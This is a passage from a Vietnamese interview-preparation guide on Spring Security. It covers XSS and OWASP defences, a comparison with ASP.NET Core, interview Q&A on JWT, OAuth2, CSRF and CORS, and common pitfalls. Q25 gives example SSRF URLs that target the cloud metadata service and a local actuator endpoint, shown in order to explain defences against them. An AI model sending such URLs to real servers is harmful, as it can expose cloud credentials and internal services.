- **Stored**: mã độc được lưu trong DB (như bình luận), chạy với mọi người xem.
- **Reflected**: mã độc nằm trong URL, server "phản chiếu" nó vào trang trả về.
- **DOM-based**: JavaScript phía client tự chèn dữ liệu không tin cậy vào DOM.

Hậu quả: đánh cắp token trong `localStorage`, thực hiện hành động thay người dùng.

Cách phòng:
- **Escape output theo đúng ngữ cảnh** (HTML, attribute, JavaScript, URL mỗi chỗ có quy tắc escape riêng). Thymeleaf `th:text` escape mặc định, còn `th:utext` thì không. React escape mặc định, trừ khi dùng `dangerouslySetInnerHTML`.
- **Sanitize HTML** do người dùng nhập khi buộc phải cho phép HTML (ví dụ trình soạn thảo rich text), dùng OWASP Java HTML Sanitizer.
- **Content-Security-Policy (CSP)**: header bảo trình duyệt chỉ chạy script từ nguồn được phép, chặn script inline. Kể cả khi kẻ tấn công chèn được `<script>`, trình duyệt cũng không chạy.
- **Cookie HttpOnly** để script không đọc được cookie phiên.

```java
http.headers(headers -> headers
        .contentSecurityPolicy(csp -> csp.policyDirectives("default-src 'self'; script-src 'self'"))
        .frameOptions(frame -> frame.deny()));   // chống clickjacking
```

`script-src 'self'` chỉ cho phép script từ chính domain của bạn, chặn mọi script inline. `frameOptions().deny()` ngăn trang bị nhúng trong `<iframe>` của trang khác, chống **clickjacking** (kẻ tấn công đặt trang của bạn trong iframe trong suốt, lừa người dùng bấm vào nút ẩn).

### 10.4. Một số lỗi khác hay hỏi

- **Mass assignment**: bind thẳng JSON request vào entity. Người dùng gửi thêm `"role": "ADMIN"` hoặc `"balance": 1000000`, và nếu entity có field đó, nó được gán luôn. Phòng: dùng **DTO riêng cho input**, chỉ chứa những field người dùng được phép sửa.
- **Insecure deserialization**: không deserialize Java object (Java serialization) từ nguồn không tin cậy, vì quá trình deserialize có thể bị lợi dụng để chạy mã. Không bật default typing toàn cục của Jackson (cho phép JSON chỉ định class sẽ được khởi tạo).
- **Actuator**: chỉ expose những gì cần, ví dụ `management.endpoints.web.exposure.include=health,info`; đặt actuator trên port riêng hoặc mạng nội bộ; bảo vệ bằng role. Endpoint `/heapdump` có thể chứa mật khẩu, token trong bộ nhớ.
- **Secrets**: không hard-code trong `application.yml` rồi commit lên git. Dùng biến môi trường, Spring Cloud Config kết hợp Vault, hoặc AWS Secrets Manager.
- **Rate limiting** cho đăng nhập và API: Bucket4j, API Gateway, `RateLimiter` của Resilience4j.
- **Logging**: không log token, mật khẩu, thông tin cá nhân; nhưng **có** log audit cho các sự kiện bảo mật (đăng nhập thất bại, đổi quyền, truy cập bị từ chối).

**Khi phỏng vấn, trả lời gọn như sau:** *"Tôi nắm OWASP Top 10 bản 2021, đứng đầu là Broken Access Control, ví dụ IDOR, phòng bằng kiểm tra ownership và deny by default. Injection phòng bằng bind parameter, riêng ORDER BY động thì whitelist. XSS phòng bằng escape output theo ngữ cảnh, sanitize HTML, CSP và cookie HttpOnly. Ngoài ra là mass assignment (dùng DTO cho input), SSRF (whitelist domain, chặn IP nội bộ), bảo vệ actuator, quản lý secret bằng Vault, cập nhật thư viện có lỗ hổng như Log4Shell, và không log token hay mật khẩu."*

---

## Góc nhìn từ .NET

| Spring Security | ASP.NET Core | Ghi chú |
|---|---|---|
| Chuỗi Servlet Filter + `FilterChainProxy` | Middleware pipeline (`UseAuthentication()`, `UseAuthorization()`) | Thứ tự quan trọng ở cả hai |
| Bean `SecurityFilterChain` | `AddAuthentication().AddJwtBearer()...` + `AddAuthorization()` | |
| Nhiều `SecurityFilterChain` theo `securityMatcher` | Nhiều authentication scheme + policy scheme / endpoint metadata | |
| `Authentication` / `SecurityContextHolder` | `ClaimsPrincipal` / `HttpContext.User` | .NET truyền qua `HttpContext` (và `AsyncLocal`), Java qua `ThreadLocal` |
| `UserDetailsService` + `PasswordEncoder` | ASP.NET Core Identity (`UserManager`, `SignInManager`, `PasswordHasher` dùng PBKDF2) | Identity là framework đầy đủ, gồm cả lưu trữ user; Spring Security không kèm schema user |
| `@PreAuthorize("hasRole('ADMIN')")` | `[Authorize(Roles = "Admin")]`, `[Authorize(Policy = "...")]` | |
| SpEL / `AuthorizationManager` tuỳ biến | Policy-based authorization: `IAuthorizationRequirement` + `AuthorizationHandler` | Policy của .NET có cấu trúc rõ ràng hơn SpEL |
| `requestMatchers(...).permitAll()` | `[AllowAnonymous]` / `.AllowAnonymous()` | |
| `oauth2ResourceServer().jwt()` | `AddJwtBearer(options => { Authority = ...; Audience = ... })` | Cả hai đều dùng discovery + JWKS |
| `oauth2Login()` | `AddOpenIdConnect()` + cookie | |
| Spring Authorization Server / Keycloak | Duende IdentityServer / OpenIddict / Keycloak / Entra ID | |
| CSRF filter (bật mặc định) | Antiforgery (`[ValidateAntiForgeryToken]`, tự động với form Razor Pages/MVC) | |
| `CorsConfigurationSource` | `AddCors()` + `UseCors()` | |
| `DelegatingSecurityContextAsyncTaskExecutor` | Không cần, vì `AsyncLocal` tự chảy theo `await` | Khác biệt lớn: Java phải tự truyền context sang thread khác |
| `AuthenticationEntryPoint` (401) / `AccessDeniedHandler` (403) | `Challenge` / `Forbid` của authentication handler | |

Những khác biệt dễ nhầm nhất khi chuyển từ .NET:

**1. Mặc định đóng hay mở.** Chỉ cần thêm `spring-boot-starter-security`, Spring Security **khoá toàn bộ ứng dụng**: mọi endpoint yêu cầu đăng nhập, và một user với mật khẩu ngẫu nhiên được sinh ra và in trong log. ASP.NET Core thì ngược lại: mọi endpoint đều mở cho tới khi bạn thêm `[Authorize]` hoặc cấu hình fallback policy. Dev .NET mới làm Spring hay bối rối vì "vừa thêm thư viện là mọi API trả 401".

**2. Tiền tố `ROLE_`.** `hasRole("X")` tự thêm tiền tố `ROLE_`, trong khi role bên .NET chỉ là claim `role` không có tiền tố. Khi map role từ token (Keycloak, Entra ID) sang Spring, bạn phải chủ động thêm tiền tố trong converter, nếu không sẽ gặp 403 khó hiểu.

**3. Truyền danh tính sang thread khác.** Bên .NET, `HttpContext.User` và `AsyncLocal` chảy theo `await` tự nhiên. Bên Java, `SecurityContextHolder` nằm trong `ThreadLocal`, nên `@Async` hay executor sẽ mất user trừ khi bạn bọc executor hoặc truyền tường minh.

**4. Cấu trúc phân quyền phức tạp.** .NET có policy-based authorization với requirement và handler rất rõ ràng, test dễ. Spring dùng biểu thức SpEL trong annotation; khi logic phức tạp, hãy chuyển sang bean riêng (`@PreAuthorize("@orderSecurity.canEdit(...)")`) hoặc `AuthorizationManager` tuỳ biến để có cấu trúc tương đương.

---

## Câu hỏi phỏng vấn thường gặp

### Cơ bản

**Q1. Spring Security hoạt động thế nào ở mức kiến trúc?**
<details><summary>Đáp án</summary>

Spring Security là một chuỗi Servlet Filter chạy trước `DispatcherServlet`: container gọi `DelegatingFilterProxy`, proxy uỷ quyền cho bean `FilterChainProxy`, bean này chọn `SecurityFilterChain` đầu tiên khớp request và chạy các filter của nó.

Các filter lần lượt nạp SecurityContext, xử lý CORS, CSRF, các filter xác thực (form, basic, bearer), anonymous, `ExceptionTranslationFilter`, và cuối cùng `AuthorizationFilter`. Request chỉ tới `DispatcherServlet` nếu qua hết. Xem Phần 1.

**Điểm cộng:** giải thích vì sao cần `DelegatingFilterProxy` (container khởi tạo filter trước khi Spring context sẵn sàng); nêu tên filter mới của 6.x (`SecurityContextHolderFilter`, `AuthorizationFilter`); biết bật log DEBUG/TRACE để xem chain.

</details>

**Q2. Authentication và Authorization khác nhau thế nào?**
<details><summary>Đáp án</summary>

Authentication là xác minh **bạn là ai** (đăng nhập, verify token), thất bại trả 401; Authorization là xác định **bạn được làm gì**, thiếu quyền trả 403.

Trong Spring, hai việc này tương ứng với `AuthenticationManager` và `AuthorizationManager`; response lỗi tương ứng do `AuthenticationEntryPoint` và `AccessDeniedHandler` tạo ra. Xem Phần 4.3.

**Điểm cộng:** nói rõ 401 "Unauthorized" thực chất nghĩa là chưa xác thực, và user anonymous bị từ chối quyền thì nhận 401 chứ không phải 403.

</details>

**Q3. Mô tả luồng xác thực username/password.**
<details><summary>Đáp án</summary>

Filter tạo `UsernamePasswordAuthenticationToken` chưa xác thực, gọi `AuthenticationManager` (`ProviderManager`), và `DaoAuthenticationProvider` tải user rồi so mật khẩu.

Cụ thể: `DaoAuthenticationProvider` gọi `UserDetailsService.loadUserByUsername`, rồi `PasswordEncoder.matches`, kiểm tra trạng thái tài khoản, trả về `Authentication` đã xác thực kèm authorities. Kết quả được lưu vào `SecurityContextHolder` (và session nếu stateful), sau đó gọi success handler. Xem Phần 2.3.

**Điểm cộng:** nhắc hai cơ chế ngầm: che giấu username không tồn tại (`hideUserNotFoundExceptions`) và chạy encoder trên hash giả để chống timing attack.

</details>

**Q4. Vì sao dùng BCrypt mà không dùng SHA-256?**
<details><summary>Đáp án</summary>

Vì SHA-256 được thiết kế để nhanh, nên GPU thử được hàng tỷ hash mỗi giây; BCrypt chậm có chủ đích, có cost điều chỉnh được và tự sinh salt.

Salt ngẫu nhiên khiến cùng mật khẩu cho ra hash khác nhau, chống rainbow table; cost cao chống brute force. Argon2id là lựa chọn hiện đại được OWASP khuyến nghị. Dùng `DelegatingPasswordEncoder` để có thể nâng cấp thuật toán sau này. Xem Phần 2.5.

**Điểm cộng:** biết BCrypt chỉ dùng 72 byte đầu, và biết cơ chế tự hash lại khi user đăng nhập bằng `UserDetailsPasswordService`.

</details>

**Q5. `WebSecurityConfigurerAdapter` còn dùng được không?**
<details><summary>Đáp án</summary>

Không. Nó deprecated từ Spring Security 5.7 và **bị xoá ở 6.0** (Spring Boot 3).

Thay bằng khai báo `@Bean SecurityFilterChain` với `HttpSecurity`, các bean `UserDetailsService`/`PasswordEncoder`, và `WebSecurityCustomizer` nếu cần. Đồng thời `antMatchers` đổi thành `requestMatchers`, `authorizeRequests` thành `authorizeHttpRequests`, `@EnableGlobalMethodSecurity` thành `@EnableMethodSecurity`, và nên dùng lambda DSL. Xem Phần 4.2.

**Điểm cộng:** nhắc cách viết không lambda bị deprecated từ 6.1 và bị loại ở Spring Security 7.

</details>

**Q6. `hasRole` khác `hasAuthority` thế nào?**
<details><summary>Đáp án</summary>

`hasRole("ADMIN")` tự thêm tiền tố và kiểm tra authority `ROLE_ADMIN`; `hasAuthority("ADMIN")` kiểm tra đúng chuỗi `ADMIN`.

Lỗi phổ biến: lưu authority `ADMIN` rồi dùng `hasRole("ADMIN")`, kết quả 403. Scope OAuth2 được map thành `SCOPE_xxx`, nên dùng `hasAuthority("SCOPE_xxx")`. Xem Phần 5.2.

**Điểm cộng:** biết Spring Security 6 báo lỗi khi viết `hasRole("ROLE_ADMIN")`, và biết dùng role hierarchy.

</details>

**Q7. JWT gồm những phần nào? Payload có được mã hoá không?**
<details><summary>Đáp án</summary>

JWT gồm Header.Payload.Signature, mỗi phần mã hoá base64url; payload **không được mã hoá**, chỉ được ký để chống sửa đổi.

Ai cầm token cũng đọc được payload, nên không đặt dữ liệu nhạy cảm vào đó. Cần giữ bí mật nội dung thì dùng JWE. Xem Phần 7.2.

**Điểm cộng:** kể được các claim chuẩn (`iss`, `sub`, `aud`, `exp`, `nbf`, `iat`, `jti`) và những gì phải kiểm tra khi verify.

</details>

**Q8. CSRF là gì? Vì sao API JWT thường tắt CSRF?**
<details><summary>Đáp án</summary>

CSRF lợi dụng việc trình duyệt tự đính cookie khi một trang khác gửi request tới site của ta; API dùng header `Authorization: Bearer` thì trình duyệt không tự gửi header đó, nên CSRF không khả thi và tắt được.

Nếu token hoặc session nằm trong cookie thì phải bật CSRF (hoặc tối thiểu SameSite kết hợp kiểm tra Origin). Xem Phần 9.1.

**Điểm cộng:** phân biệt rõ CSRF với CORS, và nhắc vấn đề CSRF token với SPA trong Spring Security 6.

</details>

### Trung cấp

**Q9. `SecurityContextHolder` lưu dữ liệu thế nào? Vấn đề gì với `@Async`?**
<details><summary>Đáp án</summary>

Mặc định lưu trong `ThreadLocal` (`MODE_THREADLOCAL`), nên code chạy ở thread khác như `@Async`, executor, `CompletableFuture` không thấy context và nhận `null`.

Cách giải: `DelegatingSecurityContextAsyncTaskExecutor` hoặc `DelegatingSecurityContextRunnable` để copy context, hoặc truyền thông tin user tường minh. Không dùng `MODE_INHERITABLETHREADLOCAL` với thread pool vì thread được dùng lại sẽ giữ context sai. Context phải được xoá sau mỗi request (`FilterChainProxy` lo). Xem Phần 3.

**Điểm cộng:** WebFlux dùng `ReactiveSecurityContextHolder`; .NET dùng `AsyncLocal` nên không gặp vấn đề này.

</details>

**Q10. 401 và 403 được tạo ra ở đâu trong Spring Security?**
<details><summary>Đáp án</summary>

Ở `ExceptionTranslationFilter`: nó bắt `AuthenticationException` và gọi `AuthenticationEntryPoint` (401 hoặc redirect login); bắt `AccessDeniedException` và gọi `AccessDeniedHandler` (403), trừ khi user là anonymous thì gọi entry point (401).

Exception chủ yếu đến từ `AuthorizationFilter`. Exception từ controller hay method security cũng được dịch, miễn là không bị `@ControllerAdvice` bắt trước. Xem Phần 4.3.

**Điểm cộng:** chỉ ra bẫy `@ExceptionHandler(Exception.class)` toàn cục nuốt `AccessDeniedException`, biến 403 thành 500.

</details>

**Q11. HS256 và RS256 khác nhau thế nào, chọn cái nào?**
<details><summary>Đáp án</summary>

HS256 là đối xứng: cùng một secret để ký và verify, nên ai verify được cũng ký được; RS256/ES256 là bất đối xứng: private key ký ở auth server, public key phân phối qua JWKS.

Với microservices hoặc auth server tách riêng, chọn RS256/ES256, đổi khoá bằng `kid`. Một service tự phát hành và tự verify thì HS256 chấp nhận được, với secret đủ mạnh. Xem Phần 7.3.

**Điểm cộng:** giải thích algorithm confusion và `alg: none`, và nói rõ luôn cố định thuật toán khi verify.

</details>

**Q12. Làm sao revoke/logout với JWT?**
<details><summary>Đáp án</summary>

Cách chính là access token ngắn hạn kết hợp thu hồi refresh token lưu trong DB; bổ sung khi cần bằng blacklist `jti`, token version theo user, hoặc introspection.

Blacklist `jti` lưu trong Redis với TTL bằng thời gian còn lại của token. Token version tăng khi đổi mật khẩu hay đăng xuất mọi thiết bị. Introspection dùng với opaque token. Đổi signing key là biện pháp khẩn cấp vô hiệu toàn bộ token. Mọi cách đều đánh đổi một phần tính stateless. Xem Phần 7.6.

**Điểm cộng:** nói rõ trade-off giữa độ trễ thu hồi (bằng thời hạn access token) và chi phí tra cứu mỗi request.

</details>

**Q13. Refresh token rotation là gì?**
<details><summary>Đáp án</summary>

Mỗi lần dùng refresh token để lấy access token mới, server cấp luôn refresh token mới và vô hiệu cái cũ.

Nếu một refresh token đã dùng lại được gửi lên, đó là dấu hiệu bị đánh cắp, nên server thu hồi toàn bộ chuỗi token của phiên đó và buộc đăng nhập lại. Refresh token được lưu dạng hash, gắn với client hoặc thiết bị. Xem Phần 7.5.

**Điểm cộng:** giải thích vì sao server không phân biệt được ai là kẻ trộm nên phải thu hồi cả "họ" token.

</details>

**Q14. `@PreAuthorize` hoạt động thế nào? Có hạn chế gì?**
<details><summary>Đáp án</summary>

`@EnableMethodSecurity` đăng ký một AOP interceptor (`AuthorizationManagerBeforeMethodInterceptor`) đánh giá biểu thức SpEL trước khi gọi method.

Hạn chế giống mọi Spring AOP proxy: self-invocation không được kiểm tra, method private/final không áp dụng. Cần cờ biên dịch `-parameters` để tham chiếu `#tenThamSo`. `@PostFilter` lọc trong bộ nhớ, không thay thế được điều kiện trong query. Xem Phần 5.4.

**Điểm cộng:** đề xuất chuyển logic phức tạp sang bean riêng (`@orderSecurity.canEdit(...)`) để dễ đọc và dễ test.

</details>

**Q15. CORS là gì? Vì sao cấu hình CORS trong `@CrossOrigin` vẫn bị lỗi khi có Spring Security?**
<details><summary>Đáp án</summary>

CORS là cơ chế trình duyệt cho phép JavaScript cross-origin đọc response; `@CrossOrigin` vẫn lỗi vì preflight `OPTIONS` không mang token, nên bị Spring Security chặn 401 trước khi tới Spring MVC.

Phải bật `http.cors(...)` để `CorsFilter` chạy trong security chain, trước filter xác thực, kèm bean `CorsConfigurationSource`. Xem Phần 9.2.

**Điểm cộng:** nhắc không dùng `*` cùng `allowCredentials`, không phản chiếu mọi Origin, và CORS không phải cơ chế bảo vệ server.

</details>

**Q16. OAuth2 và OpenID Connect khác nhau thế nào?**
<details><summary>Đáp án</summary>

OAuth2 là framework uỷ quyền, cấp access token để truy cập tài nguyên, không chuẩn hoá thông tin người dùng; OIDC là lớp xác thực trên OAuth2, thêm ID token (JWT về người dùng, dành cho client), scope `openid`, UserInfo và discovery.

Dùng access token để gọi API; ID token để client biết ai đăng nhập, không gửi ID token cho API. Xem Phần 8.3.

**Điểm cộng:** giải thích lý do không gửi ID token cho API: `aud` của nó là client, không phải API.

</details>

**Q17. Tại sao filter tự viết đánh `@Component` lại chạy hai lần?**
<details><summary>Đáp án</summary>

Vì Spring Boot tự đăng ký mọi bean `Filter` vào servlet container, trong khi bạn cũng `addFilterBefore` nó vào security chain, nên nó chạy cả ngoài và trong chain.

Cách giải: không đánh `@Component` (tạo bằng `new` trong cấu hình), hoặc tạo `FilterRegistrationBean` với `setEnabled(false)`. Xem Phần 4.4.

**Điểm cộng:** biết `OncePerRequestFilter` có cơ chế đánh dấu attribute để bỏ qua lần chạy thứ hai trong cùng request, nhưng không nên dựa vào đó để che lỗi đăng ký trùng.

</details>

### Senior

**Q18. Thiết kế authentication/authorization cho hệ thống microservices gồm SPA, mobile app, 10 service backend.**
<details><summary>Đáp án</summary>

Dùng một authorization server tập trung với OIDC, Authorization Code + PKCE cho SPA (qua BFF) và mobile, JWT ký bất đối xứng ngắn hạn, mỗi service tự verify, và Client Credentials cho giao tiếp giữa các service.

- **Authorization server** tập trung (Keycloak, Auth0, Entra ID) với OIDC.
- **SPA**: Authorization Code + PKCE, tốt nhất qua **BFF** (token giữ ở server, trình duyệt dùng session cookie HttpOnly SameSite). **Mobile**: Code + PKCE, lưu token trong Keychain/Keystore.
- **API Gateway**: validate JWT (chữ ký, exp, aud), rate limit, chuyển token xuống service. Mỗi service vẫn là resource server tự verify (zero trust), không tin header do gateway thêm vào nếu mạng không tin cậy.
- **Token**: JWT RS256/ES256 ngắn hạn, JWKS kèm `kid` để đổi khoá; `aud` riêng cho từng API.
- **Service-to-service**: Client Credentials, hoặc token exchange (RFC 8693) khi cần giữ ngữ cảnh người dùng; mTLS trong service mesh.
- **Phân quyền**: thô (coarse-grained) bằng scope/role trong token; chi tiết (ownership, ABAC) trong từng service, hoặc qua policy engine như OPA.
- **Thu hồi**: access token ngắn, refresh token rotation, introspection cho thao tác nhạy cảm.
- **Quan sát**: audit log, correlation id, cảnh báo đăng nhập bất thường.

**Điểm cộng:** giải thích vì sao vẫn verify ở từng service dù gateway đã verify (defense in depth, zero trust).

</details>

**Q19. Token JWT bị lộ (ví dụ log ra file). Xử lý thế nào ngắn hạn và dài hạn?**
<details><summary>Đáp án</summary>

Ngắn hạn: thu hồi refresh token và phiên của người dùng liên quan, blacklist `jti` tới khi hết hạn, và nếu lộ diện rộng hoặc lộ signing key thì đổi khoá. Dài hạn: lọc token khỏi log, rút ngắn thời hạn, thu hẹp audience, dùng token ràng buộc người gửi.

Token ràng buộc người gửi (sender-constrained) như DPoP (RFC 9449) hoặc token gắn với mTLS khiến token bị đánh cắp không dùng được từ máy khác. Kèm theo giám sát hành vi bất thường.

**Điểm cộng:** nói rõ đổi signing key vô hiệu mọi token của mọi người dùng, nên chỉ dùng khi thật cần.

</details>

**Q20. Spring Security 5 → 6 migration, những gì hay vỡ?**
<details><summary>Đáp án</summary>

Những chỗ hay vỡ nhất là cấu hình (adapter và matcher bị xoá), package `jakarta`, SecurityContext không tự lưu vào session, authorization áp dụng cho mọi dispatcher type, và CSRF với SPA.

- Xoá `WebSecurityConfigurerAdapter`, `antMatchers`, `authorizeRequests` (deprecated), nên phải viết lại cấu hình.
- `javax.servlet` đổi thành `jakarta.servlet`.
- SecurityContext không tự lưu vào session (`requireExplicitSave`), nên login tự viết bị mất đăng nhập ở request sau.
- Authorization áp dụng cho mọi dispatcher type, nên `/error` bị chặn và client nhận 401/403 thay vì lỗi thật.
- CSRF token được nạp trì hoãn và dùng XOR (chống BREACH), nên SPA gửi token thô từ cookie bị 403.
- `@EnableGlobalMethodSecurity` đổi thành `@EnableMethodSecurity` (thay đổi hành vi ở một số chỗ, ví dụ `@PostAuthorize` với `Mono`).
- `requestMatchers` phải phân biệt MVC matcher và Ant matcher khi có nhiều servlet (lỗi "This method cannot decide whether these patterns are Spring MVC patterns or not" ở một số bản 6.x).

Chiến lược: nâng lên 5.8 trước (có các cờ chuẩn bị cho 6), xử lý hết deprecation, rồi mới lên 6.

**Điểm cộng:** kể được kinh nghiệm thực tế về một trong các lỗi trên và cách bạn phát hiện nó.

</details>

**Q21. Thiết kế multi-tenant authorization: user chỉ thấy dữ liệu tenant của mình.**
<details><summary>Đáp án</summary>

Lấy `tenant_id` từ claim đã được xác thực trong token, giữ nó trong context theo request, và áp dụng lọc theo tenant ở tầng dữ liệu, kèm lưới an toàn ở DB.

- `tenant_id` lấy từ claim trong token đã verify, không lấy từ tham số request tuỳ ý.
- Lưu tenant vào context theo request (từ `Authentication`), và truyền sang các tác vụ async.
- Tầng dữ liệu: Hibernate `@Filter` hoặc `@TenantId` (Hibernate 6 hỗ trợ multi-tenancy kiểu discriminator), hoặc schema/database riêng cho mỗi tenant với `MultiTenantConnectionProvider`; Row-Level Security của PostgreSQL làm lưới an toàn.
- Method security kiểm tra tài nguyên thuộc tenant; có test tự động chống truy cập chéo tenant.
- Cache key phải chứa tenant.

**Điểm cộng:** nhắc lỗi hay gặp là quên tenant trong cache key hoặc trong job chạy nền không có request context.

</details>

**Q22. Làm sao chống brute-force đăng nhập?**
<details><summary>Đáp án</summary>

Kết hợp nhiều lớp: rate limit theo IP và theo username, khoá tạm thời tăng dần hoặc CAPTCHA, MFA, và thông báo lỗi chung chung.

- Rate limit theo IP và theo username (Bucket4j với Redis, hoặc ở gateway).
- Khoá tạm thời tăng dần, nhưng cẩn thận bị lợi dụng để khoá tài khoản người khác; có thể dùng khoá mềm hoặc CAPTCHA sau N lần sai.
- MFA, thông báo khi có đăng nhập lạ.
- Phát hiện credential stuffing (dùng mật khẩu bị lộ từ nơi khác), ví dụ kiểm tra mật khẩu qua API k-anonymity của Have I Been Pwned.
- Thông báo lỗi chung chung "sai username hoặc mật khẩu".
- Lắng nghe `AuthenticationFailureBadCredentialsEvent` để đếm số lần thất bại.

**Điểm cộng:** chỉ ra trade-off giữa chống brute force và nguy cơ bị lợi dụng để từ chối dịch vụ người dùng hợp lệ.

</details>

**Q23. Lưu JWT ở localStorage hay cookie? Bảo vệ quan điểm.**
<details><summary>Đáp án</summary>

Tôi ưu tiên BFF với cookie HttpOnly SameSite kèm CSRF token; nếu buộc phải để token ở SPA thì access token trong memory, refresh token trong cookie HttpOnly giới hạn path, kèm CSP chặt.

`localStorage` dễ dùng, không dính CSRF, nhưng XSS lấy được token và mang đi dùng ở nơi khác. Cookie HttpOnly Secure SameSite không đọc được bằng JS, nên XSS chỉ lạm dụng được trong phiên, nhưng cần chống CSRF và cấu hình domain/CORS cẩn thận. Xem Phần 7.7.

**Điểm cộng:** nhấn mạnh XSS là gốc rễ, phòng XSS quan trọng hơn chọn chỗ lưu.

</details>

**Q24. Resource server xác thực JWT mà không gọi auth server mỗi request. Khi auth server rotate key thì sao?**
<details><summary>Đáp án</summary>

Resource server cache JWKS; auth server publish khoá mới song song với khoá cũ, token mới mang `kid` mới, và `NimbusJwtDecoder` gặp `kid` lạ sẽ tự tải lại JWKS.

Quy trình đúng: thêm khoá mới vào JWKS **trước** khi dùng nó để ký; giữ khoá cũ trong JWKS tới khi mọi token ký bằng nó đã hết hạn rồi mới gỡ. Việc tải lại JWKS có giới hạn tần suất. Nếu khoá bị lộ thì gỡ ngay, và mọi token cũ bị từ chối. Xem Phần 8.7.

**Điểm cộng:** giải thích vì sao phải publish khoá trước khi ký (tránh resource server nhận token có `kid` chưa có trong JWKS đã cache).

</details>

**Q25. Một endpoint cho phép user upload URL ảnh để server tải về. Rủi ro và cách phòng?**
<details><summary>Đáp án</summary>

Rủi ro chính là SSRF: kẻ tấn công cho server gọi vào địa chỉ nội bộ như metadata của cloud, actuator, dịch vụ nội bộ, hoặc `file://`. Phòng bằng whitelist, chặn dải IP nội bộ và giới hạn chặt việc tải.

Ví dụ URL độc: `http://169.254.169.254/latest/meta-data/` (metadata cloud, có thể chứa credential), `http://localhost:8080/actuator`. Cách phòng:
- Chỉ cho phép `https`, whitelist domain nếu được.
- Resolve DNS và chặn dải IP private, loopback, link-local; kiểm tra lại sau mỗi redirect; chống DNS rebinding bằng cách kết nối tới đúng IP đã kiểm tra.
- Tắt follow redirect, giới hạn kích thước và thời gian tải.
- Chạy downloader trong network segment hạn chế.
- Trên AWS, dùng IMDSv2.

**Điểm cộng:** giải thích DNS rebinding: domain trả IP hợp lệ lúc kiểm tra, rồi trả IP nội bộ lúc kết nối thật.

</details>

---

## Bẫy thường gặp & câu hỏi follow-up

**1. "JWT được mã hoá nên an toàn."**
- (a) Sai: "Payload JWT được mã hoá, để thông tin user trong đó không sao."
- (b) Vì sao sai: JWT (JWS) chỉ được ký; ai cũng decode được payload bằng base64.
- (c) Đúng: "JWT chỉ chống sửa đổi, không chống đọc; không đặt dữ liệu nhạy cảm, cần bí mật thì dùng JWE."

**2. Tắt CSRF ở mọi nơi.**
- (a) Sai: "API thì tắt CSRF cho gọn."
- (b) Vì sao sai: nếu xác thực bằng session cookie hoặc JWT trong cookie, trình duyệt tự gửi cookie nên vẫn bị CSRF.
- (c) Đúng: "Chỉ tắt khi token nằm trong header `Authorization`; dùng cookie thì bật CSRF hoặc SameSite kèm kiểm tra Origin."

**3. Viết `hasRole("ROLE_ADMIN")`.**
- (a) Sai: "Authority là `ROLE_ADMIN` nên viết đúng chuỗi đó."
- (b) Vì sao sai: `hasRole` tự thêm tiền tố; Spring Security 6 báo lỗi khi tham số bắt đầu bằng `ROLE_`.
- (c) Đúng: "Viết `hasRole("ADMIN")` hoặc `hasAuthority("ROLE_ADMIN")`."

**4. Sai thứ tự quy tắc URL.**
- (a) Sai: đặt `anyRequest()` trước quy tắc cụ thể, hoặc `/api/**` permitAll trước `/api/admin/**`.
- (b) Vì sao sai: quy tắc đầu tiên khớp được áp dụng; Spring báo lỗi khởi động nếu `anyRequest()` không đứng cuối, còn trường hợp kia âm thầm mở trang admin.
- (c) Đúng: "Quy tắc cụ thể trước, chung sau, `anyRequest()` cuối cùng."

**5. Dùng `web.ignoring()` cho endpoint động.**
- (a) Sai: "Endpoint public thì cho vào `ignoring` cho nhanh."
- (b) Vì sao sai: request bỏ qua toàn bộ Spring Security, mất security header và context.
- (c) Đúng: "Dùng `permitAll()`; `ignoring` chỉ cho tài nguyên tĩnh."

**6. `@PreAuthorize` trên method được gọi nội bộ.**
- (a) Sai: "Đã có `@PreAuthorize` thì method luôn được kiểm tra."
- (b) Vì sao sai: method security chạy qua AOP proxy; self-invocation không đi qua proxy.
- (c) Đúng: "Tách sang bean khác hoặc kiểm tra ở method public được gọi từ ngoài."

**7. `@ControllerAdvice` bắt `Exception`.**
- (a) Sai: "Bắt mọi exception để trả JSON lỗi thống nhất."
- (b) Vì sao sai: nuốt `AccessDeniedException`/`AuthenticationException`, biến 403/401 thành 500.
- (c) Đúng: "Ném lại hoặc xử lý riêng hai exception bảo mật này."

**8. CORS `*` kèm credentials, hoặc phản chiếu Origin.**
- (a) Sai: "Cho `*` để frontend nào cũng gọi được."
- (b) Vì sao sai: trình duyệt từ chối `*` với credentials; phản chiếu Origin thì mở cho mọi trang, kể cả trang độc.
- (c) Đúng: "Liệt kê chính xác origin, hoặc dùng `allowedOriginPatterns` có kiểm soát."

**9. Tin role trong request body hoặc header do client gửi.**
- (a) Sai: "Client gửi kèm `role` để server biết quyền."
- (b) Vì sao sai: client sửa được mọi thứ nó gửi.
- (c) Đúng: "Quyền chỉ lấy từ token đã verify hoặc từ DB phía server."

**10. Không kiểm tra `aud` / `iss` của JWT.**
- (a) Sai: "Chữ ký đúng là đủ."
- (b) Vì sao sai: token phát cho service khác hoặc từ issuer khác vẫn qua.
- (c) Đúng: "Kiểm tra chữ ký, `exp`, `iss`, `aud`, và cố định thuật toán."

**11. Access token sống 30 ngày.**
- (a) Sai: "Đặt hạn dài để đỡ phải refresh."
- (b) Vì sao sai: token bị lộ dùng được cả tháng, mà JWT khó thu hồi.
- (c) Đúng: "Access token 5–15 phút, kèm refresh token có rotation."

**12. Log toàn bộ header request.**
- (a) Sai: "Log hết header để dễ debug."
- (b) Vì sao sai: lộ token trong file log.
- (c) Đúng: "Che (mask) header `Authorization`, cookie và các trường nhạy cảm."

**13. Lưu refresh token dạng plain text trong DB.**
- (a) Sai: "Lưu nguyên refresh token để so sánh."
- (b) Vì sao sai: DB bị lộ thì kẻ tấn công dùng được ngay mọi refresh token.
- (c) Đúng: "Lưu hash của refresh token, giống như mật khẩu."

**Các follow-up hay gặp:**

- *"Nếu dùng virtual threads thì `SecurityContextHolder` có vấn đề không?"* Trả lời: không, với mô hình thread-per-request mỗi virtual thread có `ThreadLocal` riêng; vẫn phải truyền context khi tự tạo thread mới.
- *"Làm sao test endpoint có security?"* Trả lời: dùng `@WithMockUser`, `SecurityMockMvcRequestPostProcessors.jwt()`, và `@WebMvcTest` kèm import cấu hình security.
- *"Vì sao Implicit flow bị loại bỏ?"* Trả lời: access token trả thẳng qua URL fragment nên lộ trong lịch sử trình duyệt và Referer, không gắn được với client; thay bằng Authorization Code + PKCE (Phần 8.6).

---

## Bài tập thực hành

